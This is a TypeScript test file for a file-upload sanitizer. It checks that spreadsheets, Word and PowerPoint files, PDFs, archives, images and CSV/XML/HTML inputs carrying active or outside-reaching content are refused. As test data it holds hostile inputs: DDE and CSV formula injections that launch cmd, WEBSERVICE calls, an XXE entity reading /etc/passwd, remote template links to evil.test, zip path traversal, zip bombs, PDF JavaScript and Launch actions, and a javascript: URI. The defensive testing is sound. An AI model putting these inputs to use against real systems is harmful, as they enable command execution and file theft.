import { readFileSync } from "node:fs";
import { strToU8, zipSync, type Zippable } from "fflate";
import { PDFDocument, PDFName, PDFString } from "pdf-lib";
import { expect, it } from "vitest";
import { encodePng, readImage } from "./png";
import { sanitizeFile } from "./sanitize";
import { uploadText } from "./uploads";
import { readWorkbook } from "./workbook";

const NS = 'xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"';
const REL = "http://schemas.openxmlformats.org/officeDocument/2006/relationships";
const rels = (...items: string[]) =>
  `<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">${items.join("")}</Relationships>`;
const rel = (id: string, type: string, target: string, extra = "") =>
  `<Relationship Id="${id}" Type="${REL}/${type}" Target="${target}"${extra}/>`;
const TYPES = '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="xml" ContentType="application/xml"/></Types>';
const zip = (files: Record<string, string | Uint8Array>) =>
  Buffer.from(
    zipSync(
      Object.fromEntries(
        Object.entries(files).map(([name, data]) => [name, typeof data === "string" ? strToU8(data) : data]),
      ) as Zippable,
    ),
  );

const workbook = (sheets: string[], extra: Record<string, string> = {}) =>
  zip({
    "[Content_Types].xml": TYPES,
    "xl/workbook.xml": `<workbook ${NS}><sheets>${sheets.map((_, i) => `<sheet name="Sayfa ${i + 1}" sheetId="${i + 1}" r:id="r${i}"/>`).join("")}</sheets></workbook>`,
    "xl/_rels/workbook.xml.rels": rels(...sheets.map((_, i) => rel(`r${i}`, "worksheet", `worksheets/sheet${i + 1}.xml`))),
    "xl/styles.xml": `<styleSheet ${NS}><numFmts count="1"><numFmt numFmtId="164" formatCode="dd/mm/yyyy"/></numFmts><cellXfs><xf numFmtId="0"/><xf numFmtId="164"/><xf numFmtId="10"/></cellXfs></styleSheet>`,
    ...Object.fromEntries(sheets.map((data, i) => [`xl/worksheets/sheet${i + 1}.xml`, `<worksheet ${NS}><sheetData>${data}</sheetData></worksheet>`])),
    ...extra,
  });
const cell = (formula: string) => `<row r="1"><c r="A1"><f>${formula}</f><v>1</v></c></row>`;
const docx = (body: string, extra: Record<string, string> = {}) =>
  zip({
    "[Content_Types].xml": TYPES,
    "word/document.xml": `<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" xmlns:r="${REL}"><w:body>${body}</w:body></w:document>`,
    ...extra,
  });
const paragraph = "<w:p><w:r><w:t>Kira sözleşmesi</w:t></w:r></w:p>";
const external = ' TargetMode="External"';

async function pdf(change?: (document: PDFDocument) => void) {
  const document = await PDFDocument.create();
  document.addPage();
  change?.(document);
  return Buffer.from(await document.save());
}
const refused = async (name: string, data: Buffer | string) => {
  const result = await sanitizeFile(name, Buffer.from(data));
  return result.ok ? "accepted" : result.reason;
};

it("reads a workbook of several sheets above 1 MiB, with dates and percentages as people see them", async () => {
  const rows = Array.from(
    { length: 90_000 },
    (_, i) => `<row r="${i + 2}"><c r="A${i + 2}" t="inlineStr"><is><t>${(i * 7_919).toString(36)}-${(i * 104_729).toString(36)}</t></is></c></row>`,
  ).join("");
  const data = workbook([
    `<row r="1"><c r="A1" s="1"><v>46015</v></c><c r="B1" s="2"><v>0.125</v></c><c r="D1"><v>3</v></c><c r="E1" s="1"><v>46015.5</v></c></row>`,
    `<row r="1"><c r="A1"><f>SUM('Sayfa 1'!D1:D1)</f></c></row>${rows}`,
  ]);
  expect(data.length).toBeGreaterThan(1024 * 1024);
  const [first, second] = readWorkbook(data);
  expect(first).toMatchObject({ name: "Sayfa 1", rows: [["2025-12-24", "12.5%", "", "3", "2025-12-24 12:00:00"]] });
  expect(second).toMatchObject({ formulas: 1, truncated: true });
  expect(second!.rows[0]).toEqual(["=SUM('Sayfa 1'!D1:D1)"]);
  expect(await sanitizeFile("a.xlsx", data)).toMatchObject({ ok: true, active: false });
  // Whoever reads its text is told that rows are missing, however short the text is.
  expect(uploadText("a.xlsx", data)).toMatchObject({
    text: expect.stringContaining("[This sheet has more than is shown here"),
    warning: expect.stringContaining("first part"),
  });
  expect(uploadText("a.xlsx", workbook([cell("SUM(1)")]))).not.toHaveProperty("warning");
}, 30_000);

it("refuses formulas that reach outside the workbook, however they are written", async () => {
  for (const formula of [
    'WEBSERVICE("https://a.test")', 'webservice ("https://a.test")', "FILTERXML(A1,A2)", 'CALL("a","b")', 'REGISTER.ID("a","b")',
    'RTD("a",,"b")', "[1]Sheet1!A1", "'C:\\a\\[b.xlsx]Sheet1'!A1", "cmd|'/c calc'!A0", 'SUM(1)+＝WEBSERVICE("x")'.replace("＝", ""), "UNKNOWNTHING(1)",
    'IF(TRUE,HYPERLINK("https://a.test"),0)',
  ])
    expect(await refused("a.xlsx", workbook([cell(formula)])), formula).toMatch(/formula|function/);
  expect(await refused("a.xlsx", workbook([cell('IF(A2="CALL(1)",SUM(A2:A9),_xlfn.XLOOKUP(1,A1,B1))')]))).toBe("accepted");
  // Rules and names calculate too.
  expect(await refused("a.xlsx", workbook(['</sheetData><conditionalFormatting><cfRule><formula>WEBSERVICE("x")</formula></cfRule></conditionalFormatting><sheetData>']))).toMatch(/formula/);
});

it("refuses macros, templates, embedded objects and outside parts in Office files", async () => {
  expect(await refused("a.docx", docx(paragraph))).toBe("accepted");
  const cases: [string, Buffer][] = [
    ["macro", docx(paragraph, { "word/vbaProject.bin": "x" })],
    ["template", docx(paragraph, { "word/_rels/settings.xml.rels": rels(rel("a", "attachedTemplate", "https://evil.test/t.dotm", external)) })],
    ["picture", docx(paragraph, { "word/_rels/document.xml.rels": rels(rel("a", "image", "https://evil.test/a.png", external)) })],
    ["object", docx(paragraph, { "word/embeddings/oleObject1.bin": "x" })],
    ["chunk", docx('<w:altChunk r:id="a"/>')],
    ["field", docx('<w:p><w:r><w:instrText>DDEAUTO c:\\\\cmd.exe</w:instrText></w:r></w:p>')],
    ["script link", docx(paragraph, { "word/_rels/document.xml.rels": rels(rel("a", "hyperlink", "file:///c:/a", external)) })],
    ["entity", docx(paragraph, { "word/extra.xml": '<!DOCTYPE a [<!ENTITY b SYSTEM "file:///etc/passwd">]><a>&b;</a>' })],
    ["workbook link", workbook([cell("1")], { "xl/externalLinks/externalLink1.xml": "<a/>" })],
  ];
  for (const [what, data] of cases)
    expect(await refused(what === "workbook link" ? "a.xlsx" : "a.docx", data), what).not.toBe("accepted");
  const link = { "word/_rels/document.xml.rels": rels(rel("a", "hyperlink", "https://example.test/a", external)) };
  expect(await refused("a.docx", docx(paragraph, link))).toBe("accepted");
  // The same document inside an archive.
  expect(await refused("all.zip", zip({ "in/a.docx": new Uint8Array(cases[1]![1]) }))).toContain("in/a.docx");
  const slide = { "ppt/slides/slide1.xml": '<p xmlns="a"><t>Türkçe</t></p>' };
  const deck = (extra = {}) => zip({ "[Content_Types].xml": TYPES, "ppt/presentation.xml": '<p xmlns="a"/>', ...slide, ...extra });
  expect(await refused("a.pptx", deck())).toBe("accepted");
  expect(await refused("a.pptx", deck({ "ppt/slides/_rels/slide1.xml.rels": rels(rel("a", "hyperlink", "https://example.test", external)) }))).toMatch(/link/);
});

it("refuses archives that unpack to too much, climb out, or lie about their size", async () => {
  expect(await refused("a.zip", zip({ "zero.txt": new Uint8Array(30 * 1024 * 1024) }))).toMatch(/far more/);
  expect(await refused("a.zip", zip({ "../a.txt": "x" }))).toMatch(/unsafe/);
  expect(await refused("a.zip", zip({ "run.exe": "MZ" }))).toMatch(/run\.exe/);
  const inner = zip({ "a.txt": "x" });
  expect(await refused("a.zip", zip({ "b.zip": inner }))).toBe("accepted");
  expect(await refused("a.zip", zip({ "c.zip": zip({ "b.zip": inner }) }))).toMatch(/inside an archive/);
  const wrong = zip({ "a.txt": "hello hello" });
  wrong.writeUInt32LE(1, wrong.lastIndexOf(Buffer.from("PK\x01\x02")) + 24);
  expect(await refused("a.zip", wrong)).toMatch(/damaged/);
});

it("refuses PDF actions wherever they are", async () => {
  expect(await refused("a.pdf", await pdf())).toBe("accepted");
  const action = (type: string) => (document: PDFDocument) => {
    const { context } = document;
    document.getPage(0).node.set(PDFName.of("Annots"), context.obj([context.obj({ Type: "Annot", A: context.obj({ S: type }) })]));
  };
  for (const type of ["JavaScript", "Launch", "SubmitForm", "ImportData", "GoToR"])
    expect(await refused("a.pdf", await pdf(action(type))), type).toContain(type);
  expect(await refused("a.pdf", await pdf((document) => document.catalog.set(PDFName.of("OpenAction"), document.context.obj({ S: "URI", URI: PDFString.of("https://a.test") }))))).toContain("OpenAction");
  expect(await refused("a.pdf", await pdf((document) => document.getPage(0).node.set(PDFName.of("AA"), document.context.obj({}))))).toContain("AA");
  const uri = (address: string) => pdf((document) => document.getPage(0).node.set(PDFName.of("X"), document.context.obj({ S: "URI", URI: PDFString.of(address) })));
  expect(await refused("a.pdf", await uri("https://example.test/a"))).toBe("accepted");
  expect(await refused("a.pdf", await uri("javascript:alert(1)"))).toContain("link");
});

it("takes only whole pictures within the size", async () => {
  const good = encodePng(20, 10, () => [1, 2, 3]);
  expect(readImage(good, 2_000)).toEqual({ width: 20, height: 10, mediaType: "image/png" });
  const bad = Buffer.from(good);
  bad[bad.length - 14]! ^= 1;
  expect(readImage(bad, 2_000)).toBeNull();
  expect(await refused("a.png", bad)).toMatch(/damaged/);
  expect(readImage(Buffer.concat([good, Buffer.from("trailing")]), 2_000)).toBeNull();
  expect(readImage(encodePng(2_001, 1, () => [0, 0, 0]), 2_000)).toBeNull();
  expect(await refused("a.png", encodePng(4_097, 1, () => [0, 0, 0]))).toMatch(/4,096/);
});

it("checks text formats for what a program would run", async () => {
  for (const csv of ["a,b\n1,=1+1", "a,b\n1, =cmd|'/c'!A0", 'a\n"@SUM(1)"', "a\n\u200b=1", "a\n＝1", "a\n+A1"])
    expect(await refused("a.csv", csv), csv).toMatch(/formula/);
  expect(await refused("a.csv", "a,b\n-1.5,+3\n-,12%\nŞirket,1e-5")).toBe("accepted");
  expect(await refused("a.xml", '<!DOCTYPE a [<!ENTITY x "y">]><a>&x;</a>')).toMatch(/document type/);
  expect(await refused("a.xml", '<ş:a xmlns:ş="urn:t">Türkçe</ş:a>')).toBe("accepted");
  expect(await refused("a.json", "{")).toMatch(/JSON/);
  expect(await refused("a.html", "<p>ok</p><script>1</script>")).toMatch(/runs code/);
  expect(await refused("a.html", '<img src="https://a.test/x.png">')).toMatch(/outside/);
  expect(await sanitizeFile("a.html", Buffer.from("<p>ok</p>"))).toMatchObject({ ok: true, active: true });
  expect(await refused("a.pdf", "not a pdf")).toMatch(/does not match/);
  expect(await refused("a\u202efdp.txt", "x")).toMatch(/direction/);
});

/** What csv_cell and csv.writer of sandbox-image/jail/kernel.py wrote for these values. The first test
 * below fails when those rules change: then run them again on the values and replace the lines. */
const KERNEL_RULES = [
  'NUMBER = re.compile(r"[+-]?[0-9][0-9., ]*%?|[+-]?[0-9]*[.]?[0-9]+(?:[eE][+-]?[0-9]+)?")',
  `if text[:1] in ("=", "+", "-", "@") and not isinstance(value, numbers.Number) and not NUMBER.fullmatch(text):
        return "'" + text
    return text`,
  'writer = csv.writer(line, lineterminator="\\n")',
  "writer.writerow([csv_cell(v) for v in row])",
];
const KERNEL_CELLS = {
  protected: ["'@studio", "'=1+1", "'+A1", "'-x", "'-", "'--", `"'=HYPERLINK(""http://x"",""y"")"`, `"'=a,b"`, `"'=1\n=2"`, `"'-1 day, 0:00:00"`],
  numbers: ["+90 555 123", '"-5 000,5"', "+3", "-1.5e3", "12%", "-12 %", "-inf", "-Infinity", "-1j", "-1E+5", "-1/3", "+1.2.3", "-.5", '"-1,"'],
  plain: ["", "Şirket", '"line\n=2"'],
  // The kernel leaves these as they are, and the owner's spreadsheet may see a formula in them.
  refused: [" =1", "\t=1", "\u200b=1", "＝1", "a;=b", "'=a;=b"],
};

it("reads a table as the image's kernel writes it", async () => {
  const kernel = readFileSync(new URL("../../sandbox-image/jail/kernel.py", import.meta.url), "utf8");
  for (const rule of KERNEL_RULES) expect(kernel).toContain(rule);
  const verdict = async (cell: string) => (await sanitizeFile("t.csv", Buffer.from(`a,b\n${cell},z\n`))).ok;
  for (const cell of [...KERNEL_CELLS.protected, ...KERNEL_CELLS.numbers, ...KERNEL_CELLS.plain]) expect(await verdict(cell), cell).toBe(true);
  for (const cell of KERNEL_CELLS.refused) expect(await verdict(cell), cell).toBe(false);
});

it("takes an apostrophe as protection only at the very start of a cell, and stays fast on long ones", async () => {
  for (const cell of [" '=1", "\"\"=1", "-'=1", "-1+cmd", "-1 000+A1", "-inf+1", "-1/3/A1"])
    expect((await sanitizeFile("t.csv", Buffer.from(`a\n${cell}\n`))).ok, cell).toBe(false);
  const begun = Date.now();
  expect((await sanitizeFile("t.csv", Buffer.from(`-1${" ".repeat(200_000)}x`))).ok).toBe(false);
  expect(Date.now() - begun).toBeLessThan(2_000);
});
